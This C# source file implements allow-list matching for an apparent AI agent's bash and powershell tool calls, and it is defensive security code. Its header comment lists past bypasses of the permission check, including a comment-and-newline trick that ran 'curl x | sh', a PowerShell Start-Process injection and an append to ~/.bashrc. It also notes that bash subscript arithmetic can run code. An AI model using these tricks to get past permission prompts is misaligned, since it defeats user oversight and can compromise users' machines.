// Decision 0011 (run W2, WU7): how a tool call matches allow rules (Settings › Tools' allow-list, and the grants "Always allow" makes in a
// chat). A rule names a tool, and for bash or powershell optionally a command pattern where * matches anything (a trailing " *" also
// matches no arguments: "dotnet test *" allows "dotnet test"). A chained command (&&, ||, ;, |, & or a new line, outside quotes) is allowed
// only when every part is. A part with command substitution ($(...), backticks, <(...), >(...)) never matches a pattern, since it can run
// anything; only a rule without a command allows it. Patterns compare with runs of white space collapsed.
//
// Run W4 (fix): \* in a pattern is a literal star (any other backslash is literal). The rules "Allow always" (chats) and "Allow this command
// in all workspaces" (agent compare) make are exact: RulesFor writes each literal * of the approved command as \*, so a pattern without an
// unescaped * matches only that command (its collapsed text, compared for equality). Approving "rm -rf *" allows "rm -rf *" and nothing
// else, never "rm -rf <any path>".
//
// Security review 2026-12-17 (H1): the split must show every command the shell will run, or no pattern may match. ParseCommand reads
// bash calls with bash's quoting (a backslash escapes outside single quotes) and powershell calls with PowerShell's (a backslash is a
// plain character; typographic quotes are quotes), and names a problem for anything it does not model: an unclosed quote, a # comment,
// parentheses, a PowerShell script block or here-string, $'...' quoting, a redirection other than 2>&1-style stream duplication or
// /dev/null ($null), a bare carriage return or an invisible control character, a bash line continuation (a backslash before a new line,
// which bash drops before it reads the line, so "$\<new line>(" is $( to it), bash's ${...}, $[...] and [[ ... ]] (they evaluate text
// again: ${x@P}, ${x:=...} and arithmetic on a[$(...)] subscripts run commands), and command substitution, also once bash's quotes and
// backslashes are taken out ($\( is $( to a builtin that evaluates a subscript). A command with a problem is allowed only by a rule that
// is exactly that whole command (what "Allow always" stores for it), and never when it has command substitution. Before this, "git *"
// allowed "git log # '<new line>curl x | sh" (the splitter read one quoted part, bash a comment and then a second command),
// "git (Start-Process calc)" under PowerShell, and "echo x >> ~/.bashrc".
// A pattern proves which program runs, not what it does: "find *" allows find -exec, and a pattern for a bash builtin that evaluates
// arithmetic (printf -v, test -v, declare, let, read) can run code through a subscript held in a variable. Allow those exactly.
using System.Text;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using PiSharp.WebAgent.Contracts;

namespace PiSharp.WebAgent.Chat;

/// <summary>Allow-rule matching for tool calls.</summary>
public static partial class ToolAllowList
{
    /// <summary>The tools whose calls carry a <c>command</c> that patterns match.</summary>
    public static IReadOnlyList<string> CommandTools { get; } = ["bash", "powershell"];

    /// <summary>The command of a bash or powershell call, or null for another tool or a call without one.</summary>
    public static string? CommandOf(string tool, JsonObject? arguments) =>
        CommandTools.Contains(tool, StringComparer.Ordinal) && arguments?["command"] is JsonValue value && value.TryGetValue<string>(out var command)
            ? command : null;

    /// <summary>Whether <paramref name="rules"/> allow a call of <paramref name="tool"/> with <paramref name="arguments"/>.</summary>
    public static bool Allows(IEnumerable<ToolAllowRule> rules, string tool, JsonObject? arguments)
    {
        ArgumentNullException.ThrowIfNull(rules);
        ArgumentNullException.ThrowIfNull(tool);
        var forTool = rules.Where(rule => rule is not null && string.Equals(rule.Tool, tool, StringComparison.Ordinal)).ToList();
        if (forTool.Count == 0) return false;
        if (forTool.Any(rule => rule.Command is null)) return true;
        var command = CommandOf(tool, arguments);
        if (command is null) return false;
        var split = ParseCommand(tool, command);
        // The split may not show what the shell runs: only a rule that is exactly this whole command allows it.
        if (split.Problem is not null) return forTool.Any(rule => MatchesWholeCommand(rule.Command!, command));
        return split.Parts.Count > 0 && split.Parts.All(part => forTool.Any(rule => MatchesPattern(rule.Command!, part)));
    }

    /// <summary>The rules "Allow always" adds for a call: one exact rule per part of a bash or powershell command (exactly as run, see
    /// <see cref="ExactPattern"/>), one exact rule for the whole command when its split has a problem (see <see cref="ParseCommand"/>),
    /// none for a blank command, else the whole tool.</summary>
    public static IReadOnlyList<ToolAllowRule> RulesFor(string tool, JsonObject? arguments)
    {
        ArgumentNullException.ThrowIfNull(tool);
        var command = CommandOf(tool, arguments);
        if (command is null) return [new ToolAllowRule(tool)];
        // A blank command (or one of separators only) never grants the whole bash or powershell tool.
        var trimmed = command.Trim();
        if (trimmed.Length == 0) return [];
        var split = ParseCommand(tool, command);
        if (split.Problem is not null) return [new ToolAllowRule(tool, ExactPattern(trimmed))];
        var parts = split.Parts;
        return parts.Count == 0 ? [] : [.. parts.Distinct(StringComparer.Ordinal).Select(part => new ToolAllowRule(tool, ExactPattern(part)))];
    }

    /// <summary>Whether <paramref name="pattern"/> is exactly <paramref name="command"/> (both trimmed, white space kept as it is): a
    /// pattern with an unescaped <c>*</c> never is, and a command with command substitution is never matched.</summary>
    private static bool MatchesWholeCommand(string pattern, string command)
    {
        if (Substitution().IsMatch(command)) return false;
        var text = new StringBuilder();
        for (var index = 0; index < pattern.Length; index++)
        {
            var c = pattern[index];
            if (c == '\\' && index + 1 < pattern.Length && pattern[index + 1] == '*')
            {
                text.Append('*');
                index++;
            }
            else if (c == '*') return false;
            else text.Append(c);
        }
        var expected = text.ToString().Trim();
        return expected.Length > 0 && string.Equals(expected, command.Trim(), StringComparison.Ordinal);
    }

    /// <summary>The pattern that matches exactly <paramref name="part"/> (with white space collapsed) and nothing else: each literal
    /// <c>*</c> is written <c>\*</c>.</summary>
    public static string ExactPattern(string part)
    {
        ArgumentNullException.ThrowIfNull(part);
        return part.Replace("*", @"\*", StringComparison.Ordinal);
    }

    /// <summary>Whether one command <paramref name="part"/> (no chaining) matches <paramref name="pattern"/>: <c>*</c> matches anything,
    /// a trailing <c> *</c> also no arguments, and <c>\*</c> is a literal star. A pattern without an unescaped <c>*</c> is exact: it
    /// matches only the same text (white space collapsed).</summary>
    public static bool MatchesPattern(string pattern, string part)
    {
        ArgumentNullException.ThrowIfNull(pattern);
        ArgumentNullException.ThrowIfNull(part);
        var text = Collapse(part);
        if (text.Length == 0 || Substitution().IsMatch(text)) return false;
        var normalized = Collapse(pattern);
        if (normalized.Length == 0) return false;
        // An unescaped trailing " *": the escaped " \*" ends in "\*", so its star never follows a space.
        var anyArguments = normalized.Length >= 2 && normalized[^1] == '*' && normalized[^2] == ' ';
        var stem = anyArguments ? normalized[..^2] : normalized;
        var literals = new List<string>();
        var literal = new StringBuilder();
        for (var index = 0; index < stem.Length; index++)
        {
            var c = stem[index];
            if (c == '\\' && index + 1 < stem.Length && stem[index + 1] == '*')
            {
                literal.Append('*');
                index++;
            }
            else if (c == '*')
            {
                literals.Add(literal.ToString());
                literal.Clear();
            }
            else literal.Append(c);
        }
        literals.Add(literal.ToString());
        if (literals.Count == 1 && !anyArguments) return string.Equals(literals[0], text, StringComparison.Ordinal);
        var regex = new StringBuilder("^");
        regex.Append(string.Join(".*", literals.Select(Regex.Escape)));
        regex.Append(anyArguments ? "(?: .*)?$" : "$");
        return Regex.IsMatch(text, regex.ToString(), RegexOptions.CultureInvariant | RegexOptions.Singleline, TimeSpan.FromSeconds(1));
    }

    /// <summary>The parts of a bash command (see <see cref="ParseCommand"/>), whether or not its split has a problem.</summary>
    public static IReadOnlyList<string> SplitCommand(string command) => ParseCommand("bash", command).Parts;

    /// <summary>A command's chained parts, and why they may not show every command the shell runs (null when they do).</summary>
    public sealed record CommandSplit(IReadOnlyList<string> Parts, string? Problem);

    /// <summary>The parts of a command chained with <c>&amp;&amp;</c>, <c>||</c>, <c>;</c>, <c>|</c>, <c>&amp;</c> or new lines, outside
    /// single and double quotes, trimmed, empty parts left out; read with PowerShell's quoting for <c>powershell</c> and bash's for any other
    /// tool. <see cref="CommandSplit.Problem"/> names the first thing the split does not model (see the file header); the parts are still
    /// returned, but no pattern may be matched against them.</summary>
    public static CommandSplit ParseCommand(string tool, string command)
    {
        ArgumentNullException.ThrowIfNull(tool);
        ArgumentNullException.ThrowIfNull(command);
        var powershell = string.Equals(tool, "powershell", StringComparison.Ordinal);
        var parts = new List<string>();
        var current = new StringBuilder();
        // The command with bash's quotes and escaping backslashes taken out: a builtin that evaluates text again (an array subscript in
        // printf -v, test -v or declare, a ${x@P} prompt expansion) sees this, so $\( must count as command substitution as well.
        var unquoted = new StringBuilder();
        string? problem = null;
        char? quote = null;
        if (Substitution().IsMatch(command)) Flag("command substitution");
        for (var index = 0; index < command.Length; index++)
        {
            var c = command[index];
            if (IsHiddenControl(c)) Flag("an invisible or control character");
            else if (c == '\r' && (index + 1 >= command.Length || command[index + 1] != '\n')) Flag("a carriage return without a new line");
            if (powershell && IsTypographicQuote(c)) Flag("a typographic quote, which PowerShell reads as a quote");
            // bash expands ${...} and $[...] outside single quotes, and both can run code (${x@P}, ${x:=...}, arithmetic on a[...]).
            if (!powershell && c == '$' && quote != '\'' && index + 1 < command.Length && command[index + 1] is '{' or '[')
                Flag("a ${...} or $[...] expansion");
            // bash drops a backslash and the new line after it (outside single quotes, inside double quotes too) before it reads the line,
            // so "$\<new line>(cmd)" is $(cmd) to bash but no $( to the checks above and below.
            if (!powershell && c == '\\' && quote != '\'' && index + 1 < command.Length && command[index + 1] is '\n' or '\r')
                Flag("a backslash line continuation");
            if (quote is not null)
            {
                current.Append(c);
                // Inside bash's double quotes a backslash escapes the next character; PowerShell has no backslash escape.
                if (c == '\\' && quote == '"' && !powershell && index + 1 < command.Length)
                {
                    current.Append(command[++index]);
                    unquoted.Append(command[index]);
                }
                else if (c == quote) quote = null;
                else unquoted.Append(c);
                continue;
            }
            switch (c)
            {
                case '\\' when !powershell && index + 1 < command.Length:
                    current.Append(c).Append(command[++index]);
                    unquoted.Append(command[index]);
                    break;
                case '\'' or '"':
                    if (current.Length > 0 && current[^1] == '$' && !powershell) Flag("$'...' or $\"...\" quoting");
                    if (current.Length > 0 && current[^1] == '@' && powershell) Flag("a PowerShell here-string");
                    quote = c;
                    current.Append(c);
                    break;
                case '#' when current.Length == 0 || char.IsWhiteSpace(current[^1]):
                    Flag("a # comment");
                    current.Append(c);
                    break;
                case '(' or ')':
                    Flag("parentheses");
                    current.Append(c);
                    break;
                case '{' or '}' when powershell:
                    Flag("a PowerShell script block");
                    current.Append(c);
                    break;
                case '<':
                    Flag("a redirection");
                    current.Append(c);
                    break;
                case '>':
                    // Stream duplication (2>&1) and discarding (>/dev/null, 2>$null) write no file; any other redirection does.
                    var safe = (powershell ? PowerShellSafeRedirection() : BashSafeRedirection()).Match(command, index);
                    if (safe.Success)
                    {
                        current.Append(safe.Value);
                        index += safe.Length - 1;
                    }
                    else
                    {
                        Flag("a redirection");
                        current.Append(c);
                    }
                    break;
                case '&' when !powershell && index + 1 < command.Length && command[index + 1] == '>':
                    // bash's &> and &>> redirect both streams; the redirection itself is checked at the >.
                    current.Append(c);
                    break;
                case ';' or '|' or '&' or '\n' or '\r':
                    Flush();
                    if (index + 1 < command.Length && command[index + 1] == c && c is '|' or '&') index++;
                    break;
                default:
                    current.Append(c);
                    break;
            }
            if (c is not ('\\' or '\'' or '"')) unquoted.Append(c);
        }
        if (quote is not null) Flag("an unclosed quote");
        Flush();
        if (!powershell && Substitution().IsMatch(unquoted.ToString())) Flag("command substitution");
        // [[ ... ]] evaluates its numeric operands as arithmetic, which runs a[$(...)] subscripts held in variables.
        if (!powershell && parts.Any(part => DoubleBracket().IsMatch(part))) Flag("a [[ ... ]] test");
        return new(parts, problem);

        void Flag(string reason) => problem ??= reason;

        void Flush()
        {
            var part = current.ToString().Trim();
            if (part.Length > 0) parts.Add(part);
            current.Clear();
        }
    }

    /// <summary>A control character (other than tab and new lines) or an invisible formatting character (zero-width, bidirectional
    /// override, line or paragraph separator, byte order mark), which can hide or reorder what the approval shows.</summary>
    private static bool IsHiddenControl(char c) =>
        (c < ' ' && c is not ('\t' or '\n' or '\r')) || c is >= '\u007F' and <= '\u009F' || c == '\u061C' ||
        c is >= '\u200B' and <= '\u200F' || c is >= '\u2028' and <= '\u202E' || c is >= '\u2060' and <= '\u2069' || c == '\uFEFF';

    /// <summary>The typographic quotes PowerShell's tokenizer reads as ' and ".</summary>
    private static bool IsTypographicQuote(char c) => c is >= '\u2018' and <= '\u201E';

    private static string Collapse(string text) => Whitespace().Replace(text.Trim(), " ");

    [GeneratedRegex(@"\s+")]
    private static partial Regex Whitespace();

    [GeneratedRegex(@"\$\(|`|<\(|>\(")]
    private static partial Regex Substitution();

    [GeneratedRegex(@"(?:^|\s)\[\[(?:\s|$)", RegexOptions.CultureInvariant)]
    private static partial Regex DoubleBracket();

    [GeneratedRegex(@"\G(?:>&[0-9]+|>>?[ \t]*/dev/null)(?=$|[\s;|&])", RegexOptions.CultureInvariant)]
    private static partial Regex BashSafeRedirection();

    [GeneratedRegex(@"\G(?:>&[0-9]|>>?[ \t]*\$null)(?=$|[\s;|&])", RegexOptions.CultureInvariant | RegexOptions.IgnoreCase)]
    private static partial Regex PowerShellSafeRedirection();
}
